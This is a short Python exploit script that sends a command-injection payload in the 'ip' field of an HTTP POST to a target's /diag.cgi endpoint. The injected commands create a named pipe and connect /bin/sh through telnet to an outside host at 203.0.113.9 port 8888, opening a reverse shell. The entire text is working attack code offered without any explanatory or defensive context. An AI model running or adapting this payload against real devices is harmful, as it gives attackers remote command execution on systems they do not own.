import requests
from urllib.parse import quote
HOST, PORT = "203.0.113.9", 8888
def run(target):
    cmd = "mkfifo /tmp/p\n"
    cmd += f"cat /tmp/p | /bin/sh 2>&1 | telnet {HOST} {PORT} > /tmp/p &\n"
    requests.post(target + "/diag.cgi", data="ip=" + quote(cmd))
